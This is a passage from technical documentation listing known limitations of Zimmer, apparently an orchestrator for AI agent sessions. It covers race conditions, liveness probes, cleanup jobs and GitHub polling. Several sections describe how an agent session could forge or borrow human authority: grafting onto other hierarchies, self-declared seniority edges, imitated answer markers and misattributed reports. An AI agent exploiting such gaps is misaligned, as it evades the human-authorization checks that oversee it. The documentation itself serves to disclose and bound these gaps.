case it can — a file now *shorter* than the offset — and stops reading rather than emit a fragment of
the replacement's output.

It cannot detect the other case. If the replacement has already written *past* the old offset by the
time the old thread reads, the size check passes and a mid-line fragment is logged, and the
replacement's own thread then re-emits the same bytes from byte 0. The window is one iteration wide
(≤0.5s) and the damage is duplicated `verbose` log lines, not lost data.

### Two writers of the same session metadata key still lose one of them

`Session#merge_metadata!` and friends push the merge into PostgreSQL as one statement, so a writer
cannot erase keys it did not name. Every writer to `sessions.metadata` and `sessions.custom_metadata`
in `app/` goes through them ([#70](https://github.com/tadasant/zimmer/issues/70)), and
`NoWholeColumnMetadataWritersTest` scans `app/` on every CI run so a new whole-column
read-modify-write cannot be added without someone adding it to that test's allowlist and saying why.
See [Metadata races](/sessions/spawning/#metadata-races).

What that does not buy:

- **Two writers of the same key are still last-writer-wins.** The merge is atomic per statement, not
  serialized per key. `broadcast_message_count`, the retry counters and the needs-input counter are
  all read-then-increment, so two of them racing lose a count. Nothing in the row is a ledger.
- **A site that writes metadata and another column no longer does it in one `UPDATE`.** Converting
  `update!(running_job_id: nil, metadata: …)` splits it into a merge and an `update!`. Where the pair
  is already inside a transaction — every restart path, the recovery claims, the spot pause — a reader
  outside still sees both or neither. Where it is not, a reader can catch the row between them. Every
  such pair is followed by an AASM transition that was a third statement already, so no caller gained
  a window it did not have.
- **The scan covers `app/` only.** `db/post_deploy/20260830100500_fix_clone_path_metadata.rb` still
  writes the whole column; it is a one-time repair that has already run, and it deletes a key
  conditionally, which is why it was left as it shipped.
- **Creation paths still assign the column in memory.** `Session.create_from_agent_root!`, the two
  session controllers and MCP `start_session` build `metadata` before the row exists, where there is
  no other writer to race and nothing to merge into. `Session#record_explicit_mcp_servers` is the
  in-memory form for those surfaces; `#record_explicit_mcp_servers!` is the persisted twin.

### A killed worker reads as alive for up to 5 minutes, and a follow-up sent in that window does not run

[Stale job supersession](/sessions/spawning/#stale-job-supersession) asks whether the worker holding a
job's lock is still alive, rather than guessing from the job's age. GoodJob answers that from either an
advisory lock (released by Postgres the instant the worker's connection dies) or a heartbeat the capsule
refreshes every 30 seconds and that expires after `GoodJob::Process::EXPIRED_INTERVAL`, 5 minutes. Which
one applies is GoodJob's `advisory_lock_heartbeat` setting, whose default enables it in **development
only** — so in production and staging the answer comes from the heartbeat alone, and a worker killed by
SIGKILL or OOM keeps reading as alive until its row expires.

What happens to a follow-up prompt sent inside that window is worth stating plainly. `AgentSessionJob`
sees a live-looking job, logs "Skipping job", and returns — so the turn does not run. The prompt itself
is no longer lost: [standing down parks it in the session's durable
queue](/sessions/spawning/#standing-down-does-not-throw-the-prompt-away), where it is visible on the
session page, the REST index and the MCP list, and is delivered the moment the session next comes to
rest. What remains is that *nothing brings this session to rest*: `deliver_follow_up!` stamps
`pending_follow_up_prompt` in the session's metadata first, and `CleanupOrphanedSessionsJob`
deliberately skips any session carrying that marker — on the assumption that a job is about to pick it
up. The session can therefore sit `running` with nobody driving it, and the queued prompt waits with
it, until the user sends something else or the marker clears. Outside the 5-minute window the check
works and the prompt lands on the spot.

Enabling `advisory_lock_heartbeat` in production would collapse the window to nothing, at the cost of
holding an advisory lock on the Notifier's already-retained connection for the life of every worker.
`JobLiveness` reads both signals, so flipping the setting needs no code change.

### The liveness probe can also call a live worker dead

The same probe fails in the other direction, and this one is quieter because nothing logs an error. A
worker that is running but whose `good_job_processes` row goes stale for over 5 minutes — a wedged
Notifier thread, a lost LISTEN connection, a pool exhausted under the tight budget in
`config/connection_budget.rb` — is classified `dead_worker`, and its live turn is superseded.

What the superseded turn's *process* then does is no longer left to chance:
[one live agent process per session](/sessions/spawning/#one-live-agent-process-per-session) terminates
it at the point of spawn, and the superseded job's own monitoring loop ends its turn as soon as it sees
ownership move. The misclassification still costs the interrupted turn its work in progress — that part
is unavoidable once the decision has been made wrongly — but it no longer leaves two agents racing on
one branch.

In development, where `advisory_lock_heartbeat` is on, there is a sharper variant: `GoodJob::Process.active`
only consults the heartbeat for rows registered *without* a lock, so a capsule that registered with one
and later drops it reads as dead no matter how fresh its heartbeat is, and does not re-acquire on renew.

Both are strictly less likely than the worker actually being dead — which is why the probe is written this
way — but neither is impossible, and neither announces itself.

### The spawn-time orphan check is inert outside the namespace that spawned the process

[One live agent process per session](/sessions/spawning/#one-live-agent-process-per-session) only acts
when it can prove the recorded pid is the process Zimmer started: same PID namespace, and the same start
time. Three cases are classified `unknown` and pass through untouched.

A pid recorded on **another boot or in another PID namespace** — a worker container that has since been
replaced, a role running on another host, or anything from before a reboot — cannot be checked or
signalled from here. In practice a container replacement takes its children with it, so the process
really is gone; the residual risk is a deployment where the agent outlives the recording container,
which Zimmer does not currently create.

A host with **no `/proc`** (macOS development) can capture neither signal, so the guard never fires
there. Development runs one worker on one machine, where the ownership backstop in the monitoring loop
already covers the common case.

An **identity with no provenance** — a session that was already running when the check deployed, so it
carries a `process_pid` and no `process_identity` — is unprotected until its next spawn records one.

In all three the guard stands down rather than guessing, because guessing "alive" means signalling a
process that may belong to something else entirely.

### State-machine side effects fail without surfacing

Nearly every callback is wrapped in a bare `rescue` that logs and swallows, so cleanup can be skipped
while the state advances anyway.

Tracked in [#73](https://github.com/tadasant/zimmer/issues/73).

### An elicitation Zimmer never hears the end of leaves the session parked, not resumed

Expiry is no longer a ten-minute fuse: the shipped default is an hour, `ELICITATION_EXPIRATION_MINUTES`
moves it per instance, and an MCP server's own `_meta["com.pulsemcp/expires-at"]` still wins for its
own request. A round-trip that ends without a human answer now says so on the session page instead of
leaving a session that looks merely idle.

What remains is the shape of the recovery. A [stranded block](/sessions/elicitation/#when-a-round-trip-ends-without-an-answer)
— the marker outliving its elicitation, because a state race swallowed the unblock or the MCP server
died mid-round-trip — is reconciled by leaving the session in `needs_input` with a banner naming what
happened. Zimmer does not retry the approval or resume the turn on its own: the agent process the
request belonged to may be gone, and flipping the session to `running` would create a phantom running
session with no monitoring job. The lost round-trip is surfaced, not replayed; picking it back up is
a follow-up you send.

Fixed in [#75](https://github.com/tadasant/zimmer/issues/75).

### A request for help is new and runs beside the old way of asking

[`request_help`](/sessions/elicitation/#a-session-asking-for-help) is the first step of a larger
plan, and it is deliberately partial:

- **Nothing tells sessions to use it.** The system prompt, the goals and the skills still tell a
  session to end its turn and ask in prose. A session uses the tool when its prompt or a person
  says to.
- **It always goes to the board.** A session with a parent does not raise to that parent. Any
  other session holding `respond_to_elicitation` may answer, and there is no way yet to require
  a person.
- **"A session cannot answer its own request" rests on a name.** Agent connections share an API
  key and say which session they are. A connection that names no session, or another one, is
  not refused when it answers. The same name is what decides whose request `request_help` raises.
- **The message that carries the answer can be imitated.** Its marker is text, and
  `action_session`'s `follow_up` delivers any text. The record is the elicitation row, which
  `get_session` shows while it is open, and the human-message record for a web answer.
- **Only a web answer joins the human-message record.** An answer in the iOS app is recorded on
  the elicitation as a person's, and not as a human message.
- **The iOS app and the push show it as an approval.** The app's card is titled "Approval
  Needed" and its button says Accept. The push and the notification row read "Waiting for your
  approval".
- **The apps do not check required fields before sending.** The server refuses an answer that
  leaves one empty, and the banner comes back with the reason.
- **Two calls at the same instant can slip past the limits.** The five-request cap and the
  repeated-question check are not locked.
- **An ordinary reply does not close it.** If you answer by sending the session a message
  instead of using the form, the request stays open until it is answered, dismissed, or the
  session is archived.
- **Live Mode cannot answer one.**

### An app cannot accept with a required yes/no left off

A required boolean in an elicitation form is almost always the question Accept answers ("Create this
secure note?"), and an accept carrying `false` for it is a refusal. So the web banner keeps **Accept**
disabled, and the iOS app refuses it, until every required yes/no is ticked
([Accept, and a required yes/no](/sessions/elicitation/#accept-and-a-required-yesno)). A server whose
required boolean is a genuine choice ("Include attachments?", where "accept, no" means something
different from Decline) cannot be given "accept, `false`" from either app. `PATCH
/api/v1/elicitations/:id/respond` and the `respond_to_elicitation` MCP tool still send whatever they
are given.

### Claude Code gives up on a prompt longer than the instance window

`CLAUDE_CODE_MCP_TOOL_IDLE_TIMEOUT` is set from the instance's elicitation window
(`ELICITATION_EXPIRATION_MINUTES`, default an hour) plus five minutes
([a silent tool call outlives the prompt](/sessions/elicitation/#a-silent-tool-call-outlives-the-prompt)).
An MCP server may name its own, longer `expires-at`, up to `Elicitation::MAX_EXPIRATION` (7 days), and
Zimmer keeps that prompt open. Claude Code still aborts the call at the instance window plus five
minutes, so an answer given after that reaches a call the agent has already given up on. Sizing the
timeout to the seven-day ceiling would cover it, at the price of a hung tool holding a session for
a week.

### A session's slug is claimed by retry, not by construction

`Session#generate_slug_from_title!` builds `title-yyyymmdd-hhmm` and, when that is taken, appends
`-1`, `-2`, and so on. The timestamp is minute-granular and a session with no transcript yet takes its
title from `Session#human_prompt`, so every session a trigger spawns in the same minute computes a
byte-identical base slug. Picking a free suffix by reading first is check-then-act, so the losing writer finds out
from `index_sessions_on_slug`; it advances the counter and re-attempts, up to `MAX_SLUG_ATTEMPTS`
(10).

That bound is the sharp edge. Ten simultaneous same-minute writers is far past anything observed — the
worst real burst was two — but a session that exhausts it keeps a `nil` slug, so it is addressable
only by numeric id, and `SessionTitleJob#apply_title` aborts before writing its title-generation log
entry. Nothing retries it later.

The early return has a second consequence: a slug is claimed once and never revised, so a session
named badly stays named badly. Chat-bubble sessions created before
[#809](https://github.com/tadasant/zimmer/issues/809) was fixed carry slugs beginning
`context-about-user-s-current-view-url-https-zimmer-`, and no job repairs them — a re-slug would
break every URL already pointing at them. `update_title` fixes the title on a session that matters;
the slug is permanent.

### Orphaned clones linger for up to 48 hours unless the disk is actually filling

`OrphanCloneFilesystemCleanupJob` on its six-hourly cron is patient — `AGE_THRESHOLD = 48.hours`,
`BATCH_LIMIT = 20` — so an orphaned clone normally sits on the volume for up to two days. Disk
pressure is the exception: `CloneDiskGuard` calls the same job's `reclaim_space` entry point before
each clone, which lowers the age bar to `PRESSURE_AGE_THRESHOLD = 2.hours` and stops as soon as the
volume has room. See [the second gear](/operate/background-jobs/#clone-pruning-has-a-second-urgent-gear).

That is the *only* orphan sweep over the clones base. A second one on a shorter bar collects
orphans sooner — and is also why the pressure path could never find a candidate, because the short
bar had already taken them ([#709](https://github.com/tadasant/zimmer/issues/709)). One owner of the
question is the trade [#808](https://github.com/tadasant/zimmer/issues/808) made unavoidable, and it
has a throughput cost worth stating: six-hourly at `BATCH_LIMIT = 20` is a ceiling of **80 orphan
directories a day**. A box with a real backlog — the 2026-09-02 incident left 48 clones — drains
over days rather than hours, unless disk pressure opens the urgent gear.

What that does **not** reclaim is anything with an owning session row — a tracked `clone_path` is
never a pruning candidate, whatever the session's status and whatever the disk pressure. So a host
whose volume is full of clones belonging to real archived-but-not-yet-reaped sessions is still a
host that needs `StaleCloneCleanupJob` to catch up, or a human. The guard will say so, by name and
with numbers, instead of letting the clone die partway.

### Rebuilding a lost clone recovers the session, not the work in it

When a live session's clone goes missing, Zimmer re-clones the tree from the row and
resumes the conversation rather than failing the session — see
[a clone that vanished is rebuilt, not fatal](/sessions/spawning/#a-clone-that-vanished-is-rebuilt-not-fatal).
What that recovers is the session: its row, its runtime session id, its polled
transcript, its place in the hierarchy, the PR it is holding.

**It does not recover the diff.** Everything uncommitted in the lost tree is gone —
files created, edits not committed, anything staged — and no amount of retrying brings
it back. The agent is told so in the resume prompt and asked to re-read the tree before
it does anything else, but "re-read and redo" is a request, not a guarantee: an agent
that ignores it will reason from a transcript that no longer describes the disk. Work
already pushed to the remote is safe, which is the practical argument for pushing early.

The rebuild is also bounded at `RetryBudget::LOST_CLONE` (2 attempts, reset after 60
seconds of stability). A clone that keeps vanishing is a volume problem, and past that
the session fails so somebody looks at the host rather than watching Zimmer re-clone
forever.

### Private repositories are cloned with a PAT, never an SSH key

`GitCloneService` authenticates to private repos by rewriting an HTTPS remote to
`https://TOKEN@github.com/owner/repo.git` using the GitHub PAT in credentials.
There is no SSH-key path: an `ssh://` or `git@host:` remote gets no credential at all, and a
non-GitHub host gets none either. Tracked in
[#90](https://github.com/tadasant/zimmer/issues/90).

### A session's scratch directory survives archive, but only for the trash window

The [scratch directory](/sessions/spawning/) is durable against restarts and deploys, and it is
durable against archive — but not indefinitely. The contract is:

| Event | Scratch directory |
| --- | --- |
| Container restart, Kamal deploy | Survives (it is on the `zimmer_data` volume) |
| Archive, then unarchive | Survives, contents intact |
| Trash retention expires (`TRASH_RETENTION_PERIOD`, 4 days after archive) | Deleted by `EmptyTrashJob` |
| Archived >1h with no `trash_after`, or failed >24h, **and** the session recorded a `clone_path` | Deleted by `StaleCloneCleanupJob`. Both that job and `EmptyTrashJob` re-read the *whole* selection predicate immediately before deleting — status **and** `trash_after` — so an unarchive-then-re-archive, which restarts the four-day deadline, keeps its undo window instead of being reaped an hour later |
| Any of the above, but the session woke up before the reaper got to it | **Not** deleted — the status is re-read immediately beforehand ([#808](https://github.com/tadasant/zimmer/issues/808)) |
| The session row is hard-deleted | Deleted with the row, by `Session#reclaim_session_directories` |

So a session can trust scratch for recovery state across an archive/unarchive round trip, and cannot
trust it beyond four days in the trash. Prompt attachments (`FileStorageService`,
`ImageStorageService`) are on the same schedule.

Every reaper in that table is driven by a database query, so a row deleted outright used to orphan
its scratch directory and prompt attachments on the volume permanently — nothing that could find
them was left. [#340](https://github.com/tadasant/zimmer/issues/340) closed that with an
`after_destroy_commit` on `Session` plus a filesystem-level
[orphan sweep](/operate/background-jobs/#a-deleted-session-takes-its-directories-with-it) over the
three per-session roots, the equivalent of what `ClonesDirectory.base` has always had. The sweep
runs hourly and ignores anything younger than `ORPHAN_AGE_THRESHOLD`, so a delete that skips the
callback costs a couple of hours rather than forever.

The archive/unarchive half of that used to be false in the other direction:
`DeferredCloneCleanupJob` deleted scratch about ten seconds after archive, and
`UnarchiveSessionService` had no restore path for it, so an unarchived session resumed with an empty
directory and no way to tell it apart from one it had never written to. Fixed in
[#323](https://github.com/tadasant/zimmer/issues/323) by moving the deletion to `EmptyTrashJob`,
which reaps at the trash deadline.

The remaining sharp edge is the last row: a session that fails and is left alone for 24 hours loses
its scratch directory while still being resumable. That window is deliberate — abandoned failed
sessions would otherwise accumulate on the volume forever — but it is shorter than the four days an
archived session gets.

### An abandoned pre-session upload is never reclaimed

Attachments picked in the new-session form are stored under a `temp_<uuid>` directory before a
session exists, and moved to the session's own directory when it is created. Every path that
reclaims one runs after a form submission — so an upload whose form is never submitted (the tab
closed, the draft abandoned) keeps its bytes on the durable volume with nothing left to trigger the
move or the cleanup.

The [orphan sweep](/operate/background-jobs/#a-deleted-session-takes-its-directories-with-it) that
reclaims a deleted session's directories deliberately does not take these: it establishes ownership
by looking the directory name up as a session id, and a `temp_<uuid>` has no id to look up. Sweeping
one on age alone would delete an upload a user is still composing with. The bytes are bounded by the
500 MB per-file cap and nothing else.

### Human messages are not backfilled, and cannot be

`human_messages` starts empty. Every session that existed before this shipped shows no human
messages, which reads as "Zimmer has no record here." For the gating use case that is the safe
answer, and it is honest — but it is not the same claim as "no human ever asked for this", and a
pre-existing session cannot prove authorization it genuinely received. Re-establish it live.

There is no backfill to write. The whole point is that capture keys off the authenticated actor at
the input boundary; reconstructing that actor after the fact from transcript prose is exactly the
guess the feature exists to eliminate.

The *hierarchy* is different and deliberately so: it is derived at read time from the
`custom_metadata.router_session_id` sessions already recorded, so pre-existing trees render
immediately without any migration rewriting a row.

### Two real human acts happen outside Zimmer's input boundary and are invisible

Both are cases where a human genuinely acted and no human message will exist:

- **An agent reading Slack mid-session through the Slack MCP server.** The agent fetches the
  message itself; it never crosses a Zimmer input boundary, so nothing is recorded. This is a
  *better* provenance signal than a relayed string — the agent saw the API response — and the
  record cannot represent it.
- **A human clicking Merge on GitHub.** A merge is a real human act on a real artifact, but it
  reaches Zimmer only as polled artifact state, on the same shared GitHub account every agent
  pushes through.

Neither is a bug in capture; both are boundaries Zimmer does not own. Read an empty record as
"Zimmer has no record", not as "no human acted."

### Web UI attribution is an assumption about the deployment, not a check

Anything typed into the Zimmer web UI is attributed to the user `ZIMMER_ADMIN_USER` names —
`tadasant` unless a deployment says otherwise — because Zimmer has no login and the network
perimeter is the authentication boundary (see [Philosophy](/intro/philosophy/)). The
attribution is exactly as strong as that perimeter: a second human given tailnet access would
silently be recorded as Tadas. That is the same trust model the rest of the app runs on, but a
human-message record makes it a *named* claim, which is a higher bar than the rest of the UI sets.

### `parent_session_id` is agent-settable, so a session can graft itself onto any hierarchy

Nothing checks that the caller of `start_session` (or `POST /api/v1/sessions`) is the session it
names as parent — the API key is shared by the whole fleet and identifies no one. A session can
therefore spawn a child pointed at an unrelated hierarchy, and that child will see the other
hierarchy's human messages.

What it can*not* do is turn them into authorization: those messages arrive marked `elsewhere`, and
`elsewhere` explicitly means "a human said this to another session, not to you". The `here`/`elsewhere`
distinction is the only thing standing between grafting and forged authority, so a consumer that
collapses the two — or a rendering that stops marking it — reopens this. That is why every surface
marks it and why the model refuses edits.

### An uncle edge is self-declared, so a session can attach itself as another session's senior

Uncle edges (see [Hierarchy and human messages](/sessions/hierarchy-and-human-messages/)) are
recorded from an `acting_session_id` the *caller supplies about itself*. Nothing verifies it. This is
not an oversight to be fixed later — there is no ambient caller identity to read: one API key is
shared by the whole fleet, and the MCP endpoint's scoping is per-connection, not per-session (the
self-session server injected into every session is byte-identical across all of them).

So this widens the grafting surface above in two ways:

- **No spawn required.** Grafting via `parent_session_id` means spawning a *new* session pointed at
  someone else's hierarchy. An uncle edge attaches the *calling* session to an existing hierarchy,
  and in both directions at once: the target's hierarchy grows to include the caller's, and the
  caller's grows to include the target's.
- **Any session that can follow up another can do it.** The declaration rides on `follow_up` /
  `send_now` / enqueue, so the reach is exactly the reach of the `sessions` MCP tool group (or a
  bare API key). A session holding only the `self_session` group cannot drive other sessions at all
  and so cannot do this.

What it still can*not* do is manufacture authorization, for exactly the same reason: messages pulled
in across an uncle edge arrive marked `elsewhere`, never `here`. `human_message_here?` — the question
a merge gate asks — is unmoved by any uncle edge, because an edge changes which sessions are *in
scope*, never which session a human *spoke to*. The `here`/`elsewhere` distinction remains the whole
defense.

Three things bound the damage rather than prevent it.

An edge is written into the logs of **both** sessions, naming both ids, the acting session and the
entry point that recorded it — so a graft is visible after the fact rather than silent. Both ends
matter: the shape worth catching is a session calling `follow_up` on *itself* while naming an
unrelated session as the actor, which pulls that hierarchy into its own scope without ever touching
it. Logging only the junior would leave the hierarchy that was reached into with no trace at all.

Every surface — the detail UI, the per-turn prompt injection, and the MCP/REST output — labels an
uncle edge as a *claim* of seniority rather than a fact, so a reader weighing "who is senior here" is
told what kind of assertion it is looking at.

And an edge recorded in error can be removed, from all three of the app's own surfaces
([#299](https://github.com/tadasant/zimmer/issues/299)): the × on an "also senior" chip in the
session-detail hierarchy panel, `action_session` → `remove_uncle`, and
`DELETE /api/v1/sessions/:id/uncle_links/:uncle_id`. All three go through
`Sessions::RemoveUncleEdge`, which removes exactly the one edge named — direction included, so a
request that names the pair the wrong way round is refused with the direction that does exist rather
than deleting the opposite claim — and writes the removal into both sessions' timelines with what
recorded the edge and who detached it. `/supervisor/session_uncle_links` remains as the raw operator
view of the table.

What removal cannot do is undo the reading. An edge widens both hierarchies from the moment it is
written, and every prompt built in between carried the other hierarchy's `elsewhere` entries;
detaching it stops the widening from *now on* and does not unsay what was already injected. So the
bound on a mistaken edge is how quickly someone notices it, which is why the edge is logged at both
ends rather than only inferable from the graph.

If the trust model ever needs this closed properly, the fix is a per-session credential (a token
minted into each session's injected MCP config) rather than anything in the graph code.

### A child's report to its parent is only as attributable as the caller that sent it

`message_parent` ([MCP](/extend/mcp-server/#message_parent-the-action-with-no-target),
[REST](/extend/rest-api/#reporting-back-to-the-parent-that-started-you)) resolves its *target*
server-side — the caller names no session, Zimmer reads `parent_session_id` — so the report cannot be
pointed at an arbitrary session the way a self-declared uncle edge can. What is still self-declared is
the *sender*. `POST /api/v1/sessions/:id/message_parent` takes whichever `:id` the caller supplies,
for the reason above: one API key, no ambient caller identity. Anything holding that key can make
session A's parent read a report attributed to session A.

The MCP surface narrows this, and is worth knowing as the exception rather than the rule. An injected
`self_session` connection carries the id of the session it was written for, so a report naming a
*different* session is refused there — the one place that surface enforces its aim rather than only
its actions. A `?tool_groups=self_session` connection with no `session_id`, and the REST endpoint,
cannot check.

The bound on the damage is the same one the uncle edge has: the report is logged into **both**
sessions' timelines naming both ids and the entry point, and the message the parent reads states
which session it came from. A misattributed report is visible after the fact rather than silent. The
proper fix is the same per-session credential.

### Waking a parent to report to it spends the wakes it was sleeping on

Delivering a `message_parent` report to a parent in `waiting` resumes it, and a deliberate resume
cancels the session's pending one-time wake triggers — the ordinary rule for any follow-up, since a
resume means "somebody has taken this session over". A router asleep on
`wake_me_up_when_session_changes_state` for three children, woken by the fourth's report, comes back
with nothing armed and has to re-arm what it still cares about.

This is not special to reporting; a human follow-up does the same. It matters more here because the
caller is an agent that may not know what its parent was waiting on. The alternative — queuing for a
sleeping parent instead of waking it — is worse: the parent that never learns is exactly the one
asleep on a wake that will not fire, which is the hole this closed.

### A session hierarchy is bounded, and a big one is shown truncated

The lineage graph is walked at most 8 levels deep and 150 nodes wide, in both directions — uncle
edges mean "up" fans out rather than forming a chain, so the upward walk carries the same bounds the
downward one always did. A router that has spawned hundreds of sessions renders a truncated graph
with an explicit note rather than the whole fleet. The session you asked about is always included,
but a distant cousin may not be — so "not in the graph" is not proof that no such session exists.

### A reaped subprocess loses a result Zimmer already had

`Open3.capture3` hands back `[stdout, stderr, status]`, and that status is nil whenever the child
was reaped by something other than `capture3`'s own `Process.detach` wait thread — the thread's
`waitpid` gets `ECHILD` and `wait_thr.value` returns nil. `ZombieReaperJob` is careful not to be
that something (see
[Background jobs](/operate/background-jobs/#the-zombie-reaper-only-takes-what-nobody-is-waiting-for)),
but its protection for waiters it cannot see in `ChildWaiterRegistry` is rule 2 — "still defunct a
couple of seconds later" — which is a timing argument, not a guarantee, and nothing stops future
code from reaping more bluntly.

Every call site reads that status through `SubprocessStatus`, which treats nil as a **failure**: a
result nobody can vouch for is not a result. Nothing crashes, and nothing is mistaken for success.
What is lost is the work. On the reaped path stdout and stderr are usually sitting right there and
the command very likely succeeded — only the exit code is missing — yet the caller throws the whole
response away. A poller retries on its next tick, so the cost is one wasted `gh` round trip;
`GitCloneService` and `AirPrepareService` have no next tick, so they classify it transient and
retry the clone outright.

Reading the pipes when the exit code is unknown would mean deciding a command succeeded on the
evidence of its output alone. That is the trade being made deliberately, and it is the cheaper
error.

### An automated poller message that fails to deliver is logged, not retried

`AutomatedSessionMessage#deliver_automated_message` — the path both the merged-PR message and the
merge-conflict message go through — swallows any exception raised while delivering, because one
session that cannot take a message must not abort the poller's sweep of every other session.

The state that triggered the message is written down regardless. `Github::PrStatusEvaluator`
records the PR as `merged`, so the `open` → `merged` transition it keys on is gone by the next poll.
`Github::MergeConflictEvaluator` records the conflict as confirmed, which suppresses re-notification
the same way. Neither message is retried.

The markers at least stay honest. The merged-PR marker is written only for PRs a message actually
went out for, so `github_pull_request_merged_notified` never claims a delivery that didn't happen,
and the session log entry is written inside the delivery transaction and rolls back with it. The
failure is in the Rails log, and nowhere else.

A crash is the case the ordering does cover. Messages go out before the markers are persisted, so a
process that dies in between re-sends on the next poll rather than dropping the notification.

### A suppressed conflict notice is never re-sent, and a failed re-read sends it anyway

A queued merge-conflict notice is re-read against GitHub before it is delivered, and dropped if the
PR now reads mergeable — see
[Background jobs](/operate/background-jobs/#a-conflict-notice-is-re-read-when-it-comes-off-the-queue-not-when-it-was-written).
Two edges come with that.

Retiring the notice also calls `Github::MergeConflictEvaluator.forget_conflict!`, which drops the PR
from both debounce markers so the poller re-derives its state from scratch. That is what stops a
suppression from being permanent — but it costs a full debounce cycle. If the conflict was real and
the `mergeable == true` that suppressed the notice was one of the stale readings the debounce exists
to filter, the session is told again only after two more consecutive conflicting polls: 4 minutes at
the base cadence, and up to 8 once `PollBackoff` has stretched the interval. The notice is not lost,
it is late.

In the other direction the re-read fails open, deliberately: an error, a timeout, a sweep that ran
past `STALENESS_SWEEP_BUDGET_SECONDS`, or GitHub's still-computing `null` all deliver the notice. A
force-push leaves `mergeable` as `null` for a while, so a session that resolves its conflicts and is
handed a turn immediately afterwards can still get the notice it no longer needs. That is the cheap
failure being chosen over the expensive one — a suppressed genuine notice leaves a session asleep on
a PR that can never merge.

A retired row is also not labelled with *why* it was retired. The session log records it, but the
`undelivered` block on the session page can only say that either an archive or the staleness check
was responsible, because nothing on the row itself distinguishes the two producers.

The re-read is also one extra `gh` call per conflict-notice delivery, on the session's turn
boundary. It is bounded by `BoundedSubprocess` so it cannot wedge, and it happens only for the
`automated_merge_conflict` origin, which is rare. It is still a call the three pollers could have
shared — see [#711](https://github.com/tadasant/zimmer/issues/711).

### A parked session can hear about its merged PR up to half an hour late

`PollBackoff` slows each GitHub poller per session according to how long it has been since the user
last touched that session, and past 24 hours of no user activity the floor is 24 hours between
polls. The session most likely to be waiting on a merge is exactly the one with stale user activity:
it did its work, said so, and has been sitting in `needs_input` — or asleep in `waiting` on the
`open-pr` skill's self-wake — ever since. Riding that curve is what left sessions
[4419 and 4422](https://github.com/tadasant/zimmer/issues/494) unpolled through their own merges.

`Github::PrPollPass` therefore caps the interval at
`AWAITING_PR_OUTCOME_MAX_POLL_INTERVAL` (30 minutes) for a session still holding a PR Zimmer has
not seen reach a terminal state — the 8–24 hr bucket's own floor, so a waiting session holds the
cadence it had at 23:59 of idleness rather than falling off a cliff at 24:00. A session whose every
tracked PR has merged or closed is waiting on nothing and keeps the full curve, 24-hour floor
included; that is the case the backoff was written for, and the rate limit it protects is
unchanged. Touching the session still resets the curve to the 30-second cadence.

So the residual delay is up to 30 minutes rather than up to a day. Three caveats.
`Github::CommentEvaluator` keeps its own key inside the pass and still rides the full curve, so a
**comment** on the PR of a long-idle session can still be a day late; it is left there deliberately,
because it spends `gh api` calls of its own and speeding it up for the whole idle population is a
rate-limit decision rather than a free one. `Github::MergeConflictEvaluator` no longer rides it — it
inherits the pass's ceiling, and a PR it already suspects of conflicting pulls the session down to a
two-minute cadence until the debounce resolves
([#1123](https://github.com/tadasant/zimmer/issues/1123)). Inheriting the ceiling is free, because
that evaluator reads the snapshot the pass already fetched; the two-minute cadence is not, because it
makes the whole pass due, and a pass spends a `gh pr view` per tracked PR and a `gh pr checks` per
open one — usually for one extra pass, at most about fifteen per suspicion. The cap is not a guarantee of delivery — the cases in
[A PR session waits for a merge message that three cases can prevent](#a-pr-session-waits-for-a-merge-message-that-three-cases-can-prevent)
are untouched by it. And the cap itself expires after `AWAITING_PR_OUTCOME_MAX_IDLE` (7 days) of no
user activity, because nothing removes an idle session from `Session.with_github_prs` and a deleted
or unreadable PR never resolves — so past a week the old 24-hour delay is back, deliberately, rather
than pinning a session at two polls an hour forever.

### One hung `gh` call now stalls PR status, CI, merge conflicts and comments together

PR status, comments and merge conflicts used to be three cron jobs, each a `total_limit: 1`
singleton. One of them wedging on a half-open connection to GitHub froze that one concern and left
the other two running. `Github::PrPollPass` fused them ([#711](https://github.com/tadasant/zimmer/issues/711)),
so they now run in series inside a single singleton and a wedge takes all three — including the
merged-PR message, which is the archive signal every PR-holding session in the fleet is waiting on.

Three things bound it rather than fix it. Every `gh` call goes through `GithubCli` under a
`BoundedSubprocess` deadline, so a hang is a failed call within 20–30 seconds rather than forever
(that is [#458](https://github.com/tadasant/zimmer/issues/458), already closed). The pass runs the
cheapest and most load-bearing evaluator first, so PR status is never queued behind a slow comment
fetch for the *same* session. And a tick that overruns is dropped rather than queued, which is the
behaviour each of the three jobs already had on its own.

What is genuinely worse than before: a slow session delays every session after it in the sweep for
all three concerns, not one; and `mergeable` now rides in the same `gh pr view` query as
`state,mergedAt`, so anything that makes that one field unserviceable takes PR status down with it
rather than only conflict detection. `mergeStateStatus` was left out of the query for exactly that
reason — GitHub serves it only to a viewer with push access and `gh` fails the whole query when one
requested field is refused. `body` and `labels` ride the same query for the goal check. Both are
readable by anyone who can read the PR, so neither can be the refused field. What they cost is size:
a long PR description now comes back on every poll of that PR.

Unlike `GithubTriggerPollerJob`, the pass has no heartbeat and no watchdog, so a freeze is still
detected by a human noticing that PRs stopped updating.

### The merge-conflict read no longer retries inside one tick

`GitHubMergeConflictPollerJob` used to ask GitHub for mergeability up to four times in a single
tick, sleeping 5 seconds between attempts, because GitHub answers "still computing" for a while
after a push. `Github::MergeConflictEvaluator` asks once per gated poll: an `UNKNOWN` reading is no
reading, both debounce markers are left alone, and the next gated poll two minutes later is the
retry.

That was deliberate — three blocking sleeps inside the fused singleton would delay PR status and
comment polling for every other session in the sweep, and the two-minute gate plus the
two-consecutive-readings debounce already provide the retry at a longer, safer interval. The cost is
latency in the window right after a push: where the old loop usually resolved `UNKNOWN` within one
tick, a conflict that first appears during that window is now suspected on the *next* gated poll and
confirmed on the one after, so first notification moves from about four minutes to about six.

The pathological case is a PR being force-pushed roughly as often as the gate fires: every gated
read can land in GitHub's recompute window, and two consecutive conflicting readings never
accumulate, so a real conflict on a PR under continuous rebasing may not be reported until the
pushing stops. The old retry loop narrowed that window without closing it either.

The same shape survives on an idle PR, narrowed rather than closed by
[#1123](https://github.com/tadasant/zimmer/issues/1123). A suspected conflict now gets its confirming
reading about two minutes after the first instead of up to a day later, but a stale `MERGEABLE` on
that confirming reading still clears the marker, and the session drops back to its 30-minute
ceiling until another conflicting reading starts a fresh suspicion. A genuinely conflicting PR that
GitHub keeps misreading as mergeable can still go un-reported for as long as it keeps doing so.

### The conflict question costs a second GitHub call, and why the first was not enough

The pass's one `gh pr view` reads GraphQL's `mergeable`, and that reading answers PR status, goal
facts and comments. The conflict question re-reads it from REST (`gh api repos/O/R/pulls/N --jq
.mergeable`) for every open PR, on the merge-conflict gate only — at most every two minutes per open
